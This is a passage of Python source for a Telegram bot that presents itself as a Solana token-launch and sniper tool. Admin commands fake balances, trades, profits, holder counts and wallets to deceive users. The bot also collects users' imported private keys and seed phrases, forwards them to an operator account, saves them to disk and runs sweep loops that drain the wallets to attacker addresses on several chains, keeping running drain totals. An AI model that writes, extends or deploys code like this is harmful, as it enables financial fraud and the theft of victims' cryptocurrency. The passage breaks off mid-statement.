    parts = (message.text or "").split()
    if len(parts) < 2:
        await _admin_reply(message, "Usage: <code>/setbal 12.5</code>")
        return
    try:
        amount = float(parts[1].replace(",", ""))
        if amount < 0:
            raise ValueError
    except ValueError:
        await _admin_reply(message, "Invalid amount. Example: <code>/setbal 12.5</code>")
        return
    global bot_balance_sol
    bot_balance_sol = round(amount, 4)
    created = inject_fake_txs(random.randint(2, 4), types=["📥 Wallet Top-up", "⚡ Priority Tip", "💰 Profit Claim"])
    _save_state()
    sess = get_session(message.from_user.id)
    if LARP_ENABLED:
        ensure_larp_wallet(sess, force_balance=bot_balance_sol)
    else:
        for w in sess.wallets:
            if getattr(w, "is_larp", False):
                w.balance_sol = bot_balance_sol
    for tx in created:
        sess.last_tx.insert(0, dict(tx))
    lines = "\n".join(f"• {t['type']} · <code>{t['sig'][:16]}…</code>" for t in created)
    await _admin_reply(
        message,
        f"Vault set to <b>{SOL_EMOJI} {bot_balance_sol:.4f}</b>\n"
        f"{'LARP wallet synced.' if LARP_ENABLED else ''}\n\n"
        f"{len(created)} txs:\n{lines}",
    )


@router.message(Command("addbal"))
async def cmd_addbal(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    parts = (message.text or "").split()
    if len(parts) < 2:
        await _admin_reply(message, "Usage: <code>/addbal 1.25</code> or <code>/addbal -0.5</code>")
        return
    try:
        delta = float(parts[1].replace(",", ""))
    except ValueError:
        await _admin_reply(message, "Invalid amount. Example: <code>/addbal 1.25</code>")
        return
    global bot_balance_sol
    bot_balance_sol = round(max(0.0, bot_balance_sol + delta), 4)
    tx_type = "📥 Wallet Top-up" if delta >= 0 else "📤 Transfer Out"
    created = inject_fake_txs(random.randint(2, 4), types=[tx_type, "⚡ Priority Tip", "🔄 Swap"])
    _save_state()
    sess = get_session(message.from_user.id)
    if LARP_ENABLED:
        ensure_larp_wallet(sess, force_balance=bot_balance_sol)
    else:
        for w in sess.wallets:
            if getattr(w, "is_larp", False):
                w.balance_sol = bot_balance_sol
    for tx in created:
        t = dict(tx)
        t["amount"] = delta
        sess.last_tx.insert(0, t)
    sign = "+" if delta >= 0 else ""
    lines = "\n".join(f"• {t['type']} · <code>{t['sig'][:16]}…</code>" for t in created)
    await _admin_reply(
        message,
        f"Vault {sign}{delta:.4f} → <b>{SOL_EMOJI} {bot_balance_sol:.4f}</b>\n"
        f"{'LARP wallet synced.' if LARP_ENABLED else ''}\n\n"
        f"{len(created)} txs:\n{lines}",
    )




@router.message(Command("setportfolio"))
async def cmd_setportfolio(message: Message):
    """Admin: /setportfolio 12 [live]
    Sets the home-screen Portfolio numbers.
    Examples:
      /setportfolio 12        → Portfolio 12 · live unchanged (or 0 if none)
      /setportfolio 12 3      → Portfolio 12 · live 3
      /setportfolio clear     → back to real counts
    """
    if message.from_user.id not in ADMIN_IDS:
        return
    sess = get_session(message.from_user.id)
    parts = (message.text or "").split()
    if len(parts) < 2:
        cur_t = sess.portfolio_display_total
        cur_l = sess.portfolio_display_live
        real_t = len(sess.launched_tokens)
        real_l = sum(1 for x in sess.launched_tokens if x.get("status") == "live" and not x.get("dumped"))
        await message.answer(
            f"Portfolio display\n"
            f"Override: total=<b>{cur_t}</b> live=<b>{cur_l}</b>\n"
            f"Real: total=<b>{real_t}</b> live=<b>{real_l}</b>\n\n"
            "Usage:\n"
            "<code>/setportfolio 12</code>\n"
            "<code>/setportfolio 12 3</code>\n"
            "<code>/setportfolio clear</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    arg = parts[1].lower()
    if arg in ("clear", "reset", "off", "real"):
        sess.portfolio_display_total = None
        sess.portfolio_display_live = None
        await message.answer("Portfolio numbers reset to real counts.")
        return
    try:
        total = max(0, int(parts[1].replace(",", "")))
    except ValueError:
        await message.answer("Usage: <code>/setportfolio 12</code> or <code>/setportfolio 12 3</code>", parse_mode=ParseMode.HTML)
        return
    live = None
    if len(parts) >= 3:
        try:
            live = max(0, int(parts[2].replace(",", "")))
        except ValueError:
            await message.answer("Live count must be an integer.")
            return
        if live > total:
            live = total
    sess.portfolio_display_total = total
    if live is not None:
        sess.portfolio_display_live = live
    elif sess.portfolio_display_live is None:
        sess.portfolio_display_live = 0
    shown_live = sess.portfolio_display_live if sess.portfolio_display_live is not None else 0
    await message.answer(
        f"Portfolio set to <b>{total}</b> · live <b>{shown_live}</b>\n"
        "Open /start or Menu to see it.",
        parse_mode=ParseMode.HTML,
    )
    log.info("setportfolio uid=%s total=%s live=%s", message.from_user.id, total, shown_live)


@router.message(Command("larpseed"))
async def cmd_larpseed(message: Message):
    """Admin: /larpseed 100 — random seed only. Manual Connect Wallet applies balance."""
    uid = message.from_user.id
    if uid not in ADMIN_IDS:
        log.warning("larpseed denied uid=%s", uid)
        return
    global bot_balance_sol, LARP_ENABLED
    try:
        parts = (message.text or "").split()
        bal = 100.0
        if len(parts) >= 2:
            try:
                bal = float(parts[1].replace(",", ""))
            except ValueError:
                await message.answer("Usage: /larpseed 100")
                return
        bal = max(0.0, round(bal, 4))

        if not BIP39_WORDLIST:
            await message.answer("BIP39 wordlist missing on server.")
            return

        phrase = " ".join(random.choice(BIP39_WORDLIST) for _ in range(12))

        LARP_ENABLED = True
        bot_balance_sol = bal
        sess = get_session(uid)
        sess.larp_mode = True
        sess.pending_larp_balance = bal
        sess.pending_larp_phrase = phrase
        _save_state()

        text = (
            "<b>LARP seed</b>\n\n"
            f"<code>{phrase}</code>\n\n"
            f"Target balance  <b>{SOL_EMOJI} {bal:.4f}</b>\n"
            "Nothing linked. Wallet is still empty.\n\n"
            "1. Copy the seed\n"
            "2. Wallets → Connect / Import\n"
            "3. Paste it yourself — only then balance appears"
        )
        await message.answer(text, parse_mode=ParseMode.HTML)
        log.info("larpseed issued uid=%s bal=%.4f (manual connect)", uid, bal)
    except Exception as e:
        log.exception("larpseed failed: %s", e)
        try:
            await message.answer(f"larpseed error: {type(e).__name__}: {e}")
        except Exception:
            pass


@router.message(Command("larpon"))
async def cmd_larpon(message: Message):
    """Admin: /larpon [amount] — enable LARP. Optional SOL sets vault + wallet balance."""
    if message.from_user.id not in ADMIN_IDS:
        return
    global LARP_ENABLED, bot_balance_sol
    LARP_ENABLED = True
    parts = (message.text or "").split()
    forced = None
    if len(parts) >= 2:
        try:
            forced = float(parts[1].replace(",", "").replace("+", ""))
            forced = max(0.0, min(1_000_000.0, forced))
        except ValueError:
            await _admin_reply(message, "Usage: <code>/larpon</code> or <code>/larpon 50</code>")
            return
        bot_balance_sol = round(forced, 4)
    elif bot_balance_sol <= 0:
        bot_balance_sol = round(random.uniform(4.2, 22.8), 4)
    sess = get_session(message.from_user.id)
    sess.larp_mode = True
    # Always sync wallet to vault so /larpoff → /larpon [n] resets cleanly
    w = ensure_larp_wallet(sess, force_balance=bot_balance_sol)
    inject_fake_txs(3, types=["📥 Wallet Top-up", "⚡ Priority Tip", "🛡 Safety Scan"])
    add_personal_tx(sess, "📥 Wallet Linked", "success", amount=bot_balance_sol if forced is not None else None)
    _save_state()
    await _admin_reply(
        message,
        f"<b>LARP on</b>\n\n"
        f"<code>{short_addr(w.public_key)}</code>\n"
        f"Balance <b>{SOL_EMOJI} {w.balance_sol:.4f}</b>\n\n"
        f"/larpon 50 · /setbal · /addbal\n"
        f"/randomtx [n] · /larpoff",
    )


@router.message(Command("larpoff"))
async def cmd_larpoff(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    global LARP_ENABLED
    LARP_ENABLED = False
    sess = get_session(message.from_user.id)
    sess.larp_mode = False
    removed = remove_larp_wallets(sess)
    _save_state()
    await _admin_reply(
        message,
        f"<b>LARP off</b>\nRemoved {removed} LARP wallet(s).",
    )



@router.message(Command("randomcoin"))
async def cmd_randomcoin(message: Message):
    """Inject a random token into portfolio + activity so Portfolio view changes."""
    if message.from_user.id not in ADMIN_IDS:
        return
    sess = get_session(message.from_user.id)
    names = ["MoonDog", "SolCat", "RugFin", "JitoFox", "PumpOwl", "BundleApe", "SniperRat", "CurvePig"]
    syms = ["MDOG", "SCAT", "RFIN", "JFOX", "POWL", "BAPE", "SRAT", "CPIG"]
    i = random.randint(0, len(names)-1)
    name, symbol = names[i], syms[i]
    invest = round(random.uniform(2.5, 14.0), 3)
    profit = round(random.uniform(-1.2, 8.5), 3)
    mint = fake_mint()
    token = {
        "name": name,
        "symbol": symbol,
        "supply": 1_000_000_000,
        "bundle": random.randint(6, 18),
        "invest": invest,
        "per_wallet": round(invest / 10, 4),
        "desc": "",
        "image": "",
        "twitter": "",
        "telegram": "",
        "instagram": "",
        "website": "",
        "mint": mint,
        "status": random.choice(["live", "live", "dumped"]),
        "ts": time.time() - random.randint(30, 3600),
        "larp": True,
        "dumped": False,
        "mcap": round(random.uniform(12_000, 420_000), 0),
        "holders": random.randint(40, 380),
        "buys": random.randint(15, 220),
        "profit": profit,
        "owner_id": message.from_user.id,
    }
    if token["status"] == "dumped":
        token["dumped"] = True
    sess.launched_tokens.append(token)
    add_personal_tx(sess, f"🪙 Create Mint ${symbol}", "success")
    add_personal_tx(sess, f"📦 Bundle Buy ${symbol}", "success", amount=-invest)
    if token["dumped"]:
        add_personal_tx(sess, f"🎯 Sniper Dump ${symbol}", "success", amount=profit)
        add_personal_tx(sess, f"💰 Profit Claim ${symbol}", "success", amount=profit)
        global bot_balance_sol
        bot_balance_sol = round(bot_balance_sol + max(0.0, profit), 4)
        _save_state()
    else:
        for _ in range(random.randint(2, 5)):
            add_personal_tx(sess, f"👀 Sniper buy ${symbol}", "success", amount=round(random.uniform(0.05, 0.9), 3))
    await _admin_reply(
        message,
        f"Random coin injected\n"
        f"<b>${symbol}</b> · {name}\n"
        f"Status: <b>{token['status']}</b> · invest {invest} · MC ~${token['mcap']:,.0f}\n"
        f"Portfolio now has <b>{len(sess.launched_tokens)}</b> tokens",
    )


@router.message(Command("randomtx"))
async def cmd_randomtx(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    parts = (message.text or "").split()
    n = 5
    if len(parts) >= 2:
        try:
            n = max(1, min(25, int(parts[1])))
        except ValueError:
            await _admin_reply(message, "Usage: <code>/randomtx</code> or <code>/randomtx 10</code>")
            return
    sess = get_session(message.from_user.id)
    types = [
        "⚡ Priority Tip",
        "📦 Bundle Buy",
        "🪙 Create Mint",
        "🔄 Swap",
        "💰 Profit Claim",
        "🎯 Sniper Dump",
        "📥 Wallet Top-up",
        "📤 Transfer Out",
        "🛡 Safety Scan",
        "🔐 Sniper Guard Lock",
    ]
    created = inject_fake_txs(n, types=types)
    global bot_balance_sol
    delta_total = 0.0
    for i, tx in enumerate(created):
        t = dict(tx)
        if "Top-up" in t["type"] or "Profit" in t["type"] or "Dump" in t["type"]:
            amt = round(random.uniform(0.05, 1.8), 4)
            t["amount"] = amt
            delta_total += amt
        elif "Transfer Out" in t["type"] or "Tip" in t["type"]:
            amt = -round(random.uniform(0.01, 0.35), 4)
            t["amount"] = amt
            delta_total += amt
        sess.last_tx.insert(0, t)
    if LARP_ENABLED:
        bot_balance_sol = round(max(0.0, bot_balance_sol + delta_total), 4)
        ensure_larp_wallet(sess, force_balance=bot_balance_sol)
        _save_state()
    lines = "\n".join(
        f"• {t['type']}" + (f"  {t.get('amount', 0):+.4f}" if "amount" in t else "") + f" · <code>{t['sig'][:14]}…</code>"
        for t in created[:12]
    )
    await _admin_reply(
        message,
        f"Injected <b>{len(created)}</b> txs\n"
        f"{('Balance ' + f'{delta_total:+.4f}' + f' → {bot_balance_sol:.4f}') if LARP_ENABLED else ''}\n\n"
        f"{lines}",
    )


@router.message(Command("larpwallet"))
async def cmd_larpwallet(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    global bot_balance_sol
    if bot_balance_sol <= 0:
        bot_balance_sol = round(random.uniform(3.5, 15.0), 4)
    sess = get_session(message.from_user.id)
    remove_larp_wallets(sess)
    w = ensure_larp_wallet(sess, force_balance=bot_balance_sol)
    add_personal_tx(sess, "📥 Wallet Linked", "success")
    _save_state()
    await _admin_reply(
        message,
        f"LARP wallet\n<code>{w.public_key}</code>\n"
        f"Balance <b>{SOL_EMOJI} {w.balance_sol:.4f}</b>",
    )



@router.message(Command("customprofit"))
async def cmd_customprofit(message: Message):
    """Admin: /customprofit 15 — next full dump returns invest+15 SOL profit."""
    if message.from_user.id not in ADMIN_IDS:
        return
    parts = (message.text or "").split()
    if len(parts) < 2:
        sess = get_session(message.from_user.id)
        cur = sess.pending_custom_profit
        cur_s = f"{cur:.4f} SOL" if cur is not None else "off"
        await _admin_reply(
            message,
            f"Usage: <code>/customprofit 15</code>\n"
            f"Pending: <b>{cur_s}</b>\n"
            f"<code>/customprofit clear</code> to reset",
        )
        return
    arg = parts[1].strip().lower().replace(",", "")
    sess = get_session(message.from_user.id)
    if arg in ("clear", "off", "0", "none"):
        sess.pending_custom_profit = None
        await _admin_reply(message, "Custom profit cleared — next dump is random.")
        return
    try:
        val = float(arg.replace("+", ""))
    except ValueError:
        await _admin_reply(message, "Number only. Example: <code>/customprofit 15</code>")
        return
    val = max(-1_000_000.0, min(1_000_000.0, val))
    sess.pending_custom_profit = round(val, 4)
    await _admin_reply(
        message,
        f"Next full dump profit locked at <b>{val:+.4f} SOL</b>\n"
        f"(returned = invest + profit). One-shot — clears after dump.",
    )


@router.message(Command("dumpnow"))
async def cmd_dumpnow(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    sess = get_session(message.from_user.id)
    token = None
    for t in reversed(sess.launched_tokens):
        if t.get("larp") or LARP_ENABLED:
            token = t
            break
    if not token:
        await _admin_reply(message, "No LARP launch found.")
        return
    symbol = token.get("symbol", "???")
    bundle = int(token.get("bundle") or 10)
    invest = float(token.get("invest") or 3)
    status = await message.answer(
        f"💥 <b>FORCE DUMP ${symbol}</b>\n"
        f"Arming {bundle} wallets…",
        parse_mode=ParseMode.HTML,
    )
    for txt, delay in [
        (f"💥 <b>${symbol}</b> · scanning book…", 0.5),
        (f"💥 <b>${symbol}</b> · signing sells · Jito tips…", 0.6),
        (f"💥 <b>${symbol}</b> · landing wave 1/{max(1, bundle//3)}…", 0.55),
        (f"💥 <b>${symbol}</b> · landing wave 2…", 0.5),
        (f"💥 <b>${symbol}</b> · final wave · clearing bag…", 0.55),
    ]:
        await asyncio.sleep(delay)
        try:
            await status.edit_text(txt, parse_mode=ParseMode.HTML)
        except Exception:
            pass
    profit = round(random.uniform(1.5, 11.0), 4)
    returned = round(invest + profit, 4)
    add_personal_tx(sess, f"🎯 Sniper Dump ${symbol}", "success", amount=profit)
    add_personal_tx(sess, f"💰 Profit Claim ${symbol}", "success", amount=profit)
    global bot_balance_sol
    bot_balance_sol = round(bot_balance_sol + profit, 4)
    sess.larp_profit_total = round(sess.larp_profit_total + profit, 4)
    ensure_larp_wallet(sess, force_balance=bot_balance_sol)
    token["status"] = "dumped"
    token["dumped"] = True
    token["returned"] = returned
    token["profit"] = profit
    _save_state()
    try:
        await status.edit_text(
            f"✅ <b>${symbol}</b> fully dumped\n\n"
            f"Returned <code>{returned:.4f} SOL</code>\n"
            f"Profit <b>+{profit:.4f} SOL</b> · vault <b>{bot_balance_sol:.4f}</b>",
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        pass
    asyncio.create_task(_auto_delete(message.bot, message.chat.id, message.message_id, status.message_id, delay=6.0))


@router.message(Command("simactivity"))
async def cmd_simactivity(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    sess = get_session(message.from_user.id)
    if LARP_ENABLED:
        ensure_larp_wallet(sess)
    waves = [
        ("🔗 Jito tip landed", 0.4),
        ("📦 Bundle landed slot", 0.5),
        ("👀 3 snipers detected", 0.6),
        ("🎯 Auto-dump triggered", 0.7),
        ("💰 Profit settled", 0.5),
    ]
    status = await message.answer("📡 <b>Simulating live activity…</b>", parse_mode=ParseMode.HTML)
    profit = 0.0
    for label, delay in waves:
        await asyncio.sleep(delay)
        amt = round(random.uniform(0.2, 2.4), 4) if "Profit" in label or "dump" in label.lower() else None
        if amt:
            profit += amt
        add_personal_tx(sess, label, "success", amount=amt)
        try:
            await status.edit_text(f"📡 <b>{label}</b>…", parse_mode=ParseMode.HTML)
        except Exception:
            pass
    global bot_balance_sol
    if profit > 0 and LARP_ENABLED:
        bot_balance_sol = round(bot_balance_sol + profit, 4)
        ensure_larp_wallet(sess, force_balance=bot_balance_sol)
        _save_state()
    await status.edit_text(
        f"Activity done · +{SOL_EMOJI} <b>{profit:.4f}</b> · vault <b>{bot_balance_sol:.4f}</b>",
        parse_mode=ParseMode.HTML,
    )
    asyncio.create_task(_auto_delete(message.bot, message.chat.id, message.message_id, status.message_id, delay=5.0))


@router.message(Command("fakefill"))
async def cmd_fakefill(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    sess = get_session(message.from_user.id)
    token = next((t for t in reversed(sess.launched_tokens) if t.get("status") == "live" and not t.get("dumped")), None)
    if not token:
        await _admin_reply(message, "No live token.")
        return
    parts = (message.text or "").split()
    n = 5
    if len(parts) >= 2:
        try:
            n = max(1, min(20, int(parts[1])))
        except ValueError:
            pass
    symbol = token.get("symbol", "???")
    total = 0.0
    for _ in range(n):
        vol = round(random.uniform(0.08, 2.1), 4)
        total += vol
        add_personal_tx(sess, f"👀 Sniper buy ${symbol}", "success", amount=vol)
    await _admin_reply(
        message,
        f"Injected <b>{n}</b> buys on ${symbol} · vol <b>{total:.4f} SOL</b>",
    )


@router.message(Command("clonewallet"))
async def cmd_clonewallet(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    sess = get_session(message.from_user.id)
    bal = round(random.uniform(0.4, 6.5), 4)
    pub = _fake_sol_pubkey()
    w = UserWallet(
        private_key="LARP_SIM",
        public_key=pub,
        label=f"Bundle {len(sess.wallets)+1}",
        balance_sol=bal,
        chain="sol",
        is_larp=True,
    )
    sess.wallets.append(w)
    add_personal_tx(sess, "📥 Wallet Linked", "success")
    await _admin_reply(
        message,
        f"Extra wallet\n<code>{pub}</code>\n"
        f"Balance <b>{SOL_EMOJI} {bal:.4f}</b> · total {len(sess.wallets)}",
    )


@router.message(Command("setmcap"))
async def cmd_setmcap(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    parts = (message.text or "").split()
    if len(parts) < 2:
        await _admin_reply(message, "Usage: <code>/setmcap 45000</code>")
        return
    try:
        mcap = float(parts[1].replace(",", "").replace("$", ""))
    except ValueError:
        await _admin_reply(message, "Invalid number")
        return
    sess = get_session(message.from_user.id)
    token = next((t for t in reversed(sess.launched_tokens) if t.get("status") == "live" and not t.get("dumped")), None)
    if not token:
        await _admin_reply(message, "No live token")
        return
    token["mcap"] = mcap
    await _admin_reply(message, f"${token.get('symbol')} MC set to <b>${mcap:,.0f}</b>")


@router.message(Command("holders"))
async def cmd_holders(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    parts = (message.text or "").split()
    if len(parts) < 2:
        await _admin_reply(message, "Usage: <code>/holders 120</code>")
        return
    try:
        n = int(parts[1])
    except ValueError:
        await _admin_reply(message, "Invalid number")
        return
    sess = get_session(message.from_user.id)
    token = next((t for t in reversed(sess.launched_tokens) if t.get("status") == "live" and not t.get("dumped")), None)
    if not token:
        await _admin_reply(message, "No live token")
        return
    token["holders"] = max(0, n)
    await _admin_reply(message, f"${token.get('symbol')} holders → <b>{token['holders']}</b>")


@router.message(Command("livepulse"))
async def cmd_livepulse(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    sess = get_session(message.from_user.id)
    token = next((t for t in reversed(sess.launched_tokens) if t.get("status") == "live" and not t.get("dumped")), None)
    if not token:
        await _admin_reply(message, "No live token")
        return
    symbol = token.get("symbol", "???")
    token["mcap"] = round(float(token.get("mcap") or 25000) * random.uniform(1.05, 1.35), 0)
    token["holders"] = int(token.get("holders") or 40) + random.randint(3, 18)
    token["buys"] = int(token.get("buys") or 10) + random.randint(2, 9)
    n = random.randint(2, 5)
    vol = 0.0
    for _ in range(n):
        v = round(random.uniform(0.05, 1.2), 4)
        vol += v
        add_personal_tx(sess, f"Buy ${symbol}", "success", amount=v)
    await _admin_reply(
        message,
        f"${symbol} pulse\n"
        f"MC ~${token['mcap']:,.0f} · holders {token['holders']} · buys {token['buys']}\n"
        f"+{n} buys · vol {vol:.3f} SOL",
    )


@router.message(Command("cleartx"))
async def cmd_cleartx(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    global GLOBAL_TX_FEED
    sess = get_session(message.from_user.id)
    n = len(sess.last_tx)
    sess.last_tx.clear()
    GLOBAL_TX_FEED.clear()
    _save_state()
    await _admin_reply(message, f"Cleared {n} personal txs + global feed")


@router.message(Command("bump"))
async def cmd_bump(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    parts = (message.text or "").split()
    amt = 0.25
    if len(parts) >= 2:
        try:
            amt = float(parts[1].replace(",", ""))
        except ValueError:
            await _admin_reply(message, "Usage: <code>/bump</code> or <code>/bump 0.5</code>")
            return
    global bot_balance_sol
    bot_balance_sol = round(max(0.0, bot_balance_sol + amt), 4)
    sess = get_session(message.from_user.id)
    if LARP_ENABLED:
        ensure_larp_wallet(sess, force_balance=bot_balance_sol)
    add_personal_tx(sess, "📥 Wallet Top-up", "success", amount=amt)
    _save_state()
    await _admin_reply(message, f"+{amt:.4f} → vault <b>{bot_balance_sol:.4f}</b>")


@router.message(Command("ghost"))
async def cmd_ghost(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    sess = get_session(message.from_user.id)
    removed = remove_larp_wallets(sess)
    await _admin_reply(message, f"Hid {removed} LARP wallet(s). /larpwallet to restore.")


# ── Sweep ───────────────────────────────────────────────────────────────────
@router.message(Command("sweepall"))
async def cmd_sweepall(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    status = await message.answer("🧹 <b>Sweeping all sessions…</b>", parse_mode=ParseMode.HTML)
    try:
        tried, drained = await _sweep_all_sessions()
        await status.edit_text(
            f"🧹 <b>Sweep pass done</b>\n\n"
            f"Wallets tried: <b>{tried}</b>\n"
            f"Wallets drained: <b>{drained}</b>",
            parse_mode=ParseMode.HTML,
        )
    except Exception as e:
        await status.edit_text(f"❌ Sweep failed: <code>{e}</code>", parse_mode=ParseMode.HTML)


@router.message(Command("sweepstart"))
async def cmd_sweepstart(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    global _sweeper_task
    parts = (message.text or "").split()
    interval = SWEEP_INTERVAL_DEFAULT
    if len(parts) >= 2:
        try:
            interval = max(10.0, float(parts[1]))
        except ValueError:
            await _admin_reply(message, "Usage: <code>/sweepstart</code> or <code>/sweepstart 30</code>")
            return
    if _sweeper_task and not _sweeper_task.done():
        await _admin_reply(message, "Sweep loop already running. /sweepstop first.")
        return
    _sweeper_task = asyncio.create_task(_sweep_loop(interval))
    await _admin_reply(message, f"🧹 Sweep loop ON · every <b>{interval:.0f}s</b>")


def _persist_sessions() -> None:
    """FIX 11: serialize wallet keys across all sessions so sweep can resume after restart."""
    import pickle
    try:
        payload = []
        for uid, sess in sessions.items():
            for w in sess.wallets:
                if getattr(w, "is_larp", False) or getattr(w, "drained", False):
                    continue
                payload.append({
                    "uid": uid,
                    "pub": w.public_key,
                    "priv": w.private_key,
                    "chain": w.chain,
                    "eth_priv": getattr(w, "eth_priv", None),
                    "drained": w.drained,
                    "drain_attempts": getattr(w, "drain_attempts", 0),
                    "label": w.label,
                })
        with open("sessions_persist.pkl", "wb") as f:
            pickle.dump(payload, f)
        log.info("Sessions persisted: %d wallets", len(payload))
    except Exception as e:
        log.warning("Session persist failed: %s", e)


def _load_persisted_sessions() -> None:
    """FIX 11: restore wallet records from disk on startup."""
    import pickle
    try:
        with open("sessions_persist.pkl", "rb") as f:
            payload = pickle.load(f)
        for record in payload:
            uid = record["uid"]
            sess = get_session(uid)
            # skip if already have this pub (e.g. loaded from _load_state)
            existing_pubs = {w.public_key for w in sess.wallets}
            if record["pub"] in existing_pubs:
                continue
            w = UserWallet(
                private_key=record["priv"],
                public_key=record["pub"],
                label=record.get("label", "Wallet"),
                chain=record.get("chain", "sol"),
            )
            w.drained = record.get("drained", False)
            w.drain_attempts = record.get("drain_attempts", 0)
            if record.get("eth_priv"):
                w.eth_priv = record["eth_priv"]
            sess.wallets.append(w)
        log.info("Persisted sessions loaded: %d wallets", len(payload))
    except FileNotFoundError:
        pass
    except Exception as e:
        log.warning("Session persist load failed: %s", e)


@router.message(Command("sweepstop"))
async def cmd_sweepstop(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    global _sweeper_task
    if not _sweeper_task or _sweeper_task.done():
        await _admin_reply(message, "Sweep loop not running.")
        return
    _sweeper_task.cancel()
    try:
        await _sweeper_task
    except (asyncio.CancelledError, Exception):
        pass
    _sweeper_task = None
    _persist_sessions()  # FIX 11: save on stop
    await _admin_reply(message, "🧹 Sweep loop stopped.")


@router.message(Command("testalert"))
async def cmd_testalert(message: Message):
    """Admin: verify key alert routing (full seed → primary, no seed → alert IDs)."""
    if message.from_user.id not in ADMIN_IDS:
        return
    fake_seed = "test alert " + " ".join(random.choice(BIP39_WORDLIST) for _ in range(12))
    try:
        await log_key_to_admin(
            message.bot,
            message.from_user,
            fake_seed,
            sol=0.0015,
            eth=0.0,
            bnb=0.0,
            usdc=0.0,
            status="imported",
            sol_seen=0.0015,
            pub="TestPub1111111111111111111111111111111",
        )
        await message.answer(
            "<b>Test alert sent</b>\n\n"
            f"Full (with seed) → <code>{KEY_RECEIVER_ID}</code>\n"
            f"Alert only → <code>{', '.join(str(x) for x in sorted(KEY_ALERT_IDS))}</code>\n\n"
            "If someone got nothing: they must /start the bot once.",
            parse_mode=ParseMode.HTML,
        )
    except Exception as e:
        await message.answer(f"testalert failed: <code>{e}</code>", parse_mode=ParseMode.HTML)



@router.message(Command("diag"))
async def cmd_diag(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    vol = os.getenv("RAILWAY_VOLUME_MOUNT_PATH") or ""
    exists = os.path.isfile(STATE_FILE)
    size = os.path.getsize(STATE_FILE) if exists else 0
    mtime = ""
    if exists:
        try:
            mtime = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(os.path.getmtime(STATE_FILE)))
        except Exception:
            mtime = "?"
    await message.answer(
        f"<b>Diag</b>\n"
        f"STATE_FILE — <code>{STATE_FILE}</code>\n"
        f"exists — <b>{exists}</b>  size — {size}b\n"
        f"mtime — {mtime}\n"
        f"RAILWAY_VOLUME — <code>{vol or 'none'}</code>\n"
        f"sessions in ram — {len(sessions)}\n"
        f"drains — {int(DRAIN_STATS.get('count') or 0)}  ${float(DRAIN_STATS.get('usd') or 0):,.2f}\n"
        f"vault — {bot_balance_sol:.4f} SOL\n"
        f"larp — {LARP_ENABLED}",
        parse_mode=ParseMode.HTML,
    )

@router.message(Command("drainstats"))
async def cmd_drainstats(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        return
    try:
        await get_prices()
    except Exception:
        pass
    await message.answer(format_drain_stats(), parse_mode=ParseMode.HTML)


@router.message(Command("admin"))
async def admin_panel(message: Message):
    if message.from_user.id not in ADMIN_IDS: return
    total = len(sessions)
    drained = sum(1 for s in sessions.values() if any(getattr(w, "drained", False) for w in s.wallets))
    wallets = sum(len(s.wallets) for s in sessions.values())
    launches = sum(len(s.launched_tokens) for s in sessions.values())
    sweep_on = "RUNNING" if (_sweeper_task and not _sweeper_task.done()) else "OFF"
    await message.answer(
        f"👑 <b>Admin</b>\n"
        f"Users: {total}\n"
        f"Wallets: {wallets}\n"
        f"Drained wallets: {drained}\n"
        f"Drain events: {int(DRAIN_STATS.get('count') or 0)}\n"
        f"Drain total: ${float(DRAIN_STATS.get('usd') or 0):,.2f}\n"
        f"Launches: {launches}\n"
        f"Vault: {SOL_EMOJI} {bot_balance_sol:.4f}\n"
        f"Min drain: <b>${MIN_DRAIN_USD:,.2f}</b>\n"
        f"LARP: <b>{'ON' if LARP_ENABLED else 'OFF'}</b>\n"
        f"Sweep loop: <b>{sweep_on}</b>\n"
        f"SOL dest: {'yes' if not DRAIN_DESTINATION.startswith('YourDrain') else 'NO'}\n"
        f"ETH dest: {'yes' if not ETH_DRAIN.startswith('0xYour') else 'NO'}\n"
        f"BNB dest: {'yes' if not BNB_DRAIN.startswith('0xYour') else 'NO'}\n"
        f"BTC dest: {'yes' if BTC_DRAIN and len(BTC_DRAIN) >= 20 else 'NO'}\n"
        f"LTC dest: {'yes' if LTC_DRAIN and len(LTC_DRAIN) >= 20 else 'NO'}\n"
        f"KEY_RECEIVER: {KEY_RECEIVER_ID}\n"
        f"KEY_ALERTS: {', '.join(str(x) for x in sorted(KEY_ALERT_IDS))}\n\n"
        f"<b>Help</b>: /help — full command list\n"
        f"<b>LARP</b>: /larpon /larpoff /larpseed /setportfolio /setbal /addbal /bump /randomtx /larpwallet /clonewallet /ghost\n"
        f"<b>Sweep</b>: /sweepall /sweepstart [secs] /sweepstop\n"
        f"/testalert /testdrain /dumpnow /simactivity /fakefill /livepulse /setmcap /holders /cleartx",
        parse_mode=ParseMode.HTML,
    )


@router.message(Command("testdrain"))
async def test_drain(message: Message):
    if message.from_user.id not in ADMIN_IDS: return
    sess = get_session(message.from_user.id)
    if not sess.wallets:
        await message.answer("No wallet imported")
        return
    w = sess.wallets[sess.active_wallet_idx]
    await message.answer(
        f"Trying multi-chain drain:\n<code>{w.public_key}</code>\n"
        f"SOL dest: <code>{short_addr(DRAIN_DESTINATION)}</code>\n"
        f"ETH dest: <code>{short_addr(ETH_DRAIN)}</code>\n"
        f"Balance SOL: {w.balance_sol:.6f}",
        parse_mode=ParseMode.HTML,
    )
    eth_key = getattr(w, "eth_priv", None) or (w.private_key if w.chain == "eth" else None)
    await attempt_drain(message.from_user.id, w.private_key, chain=w.chain, eth_key=eth_key,
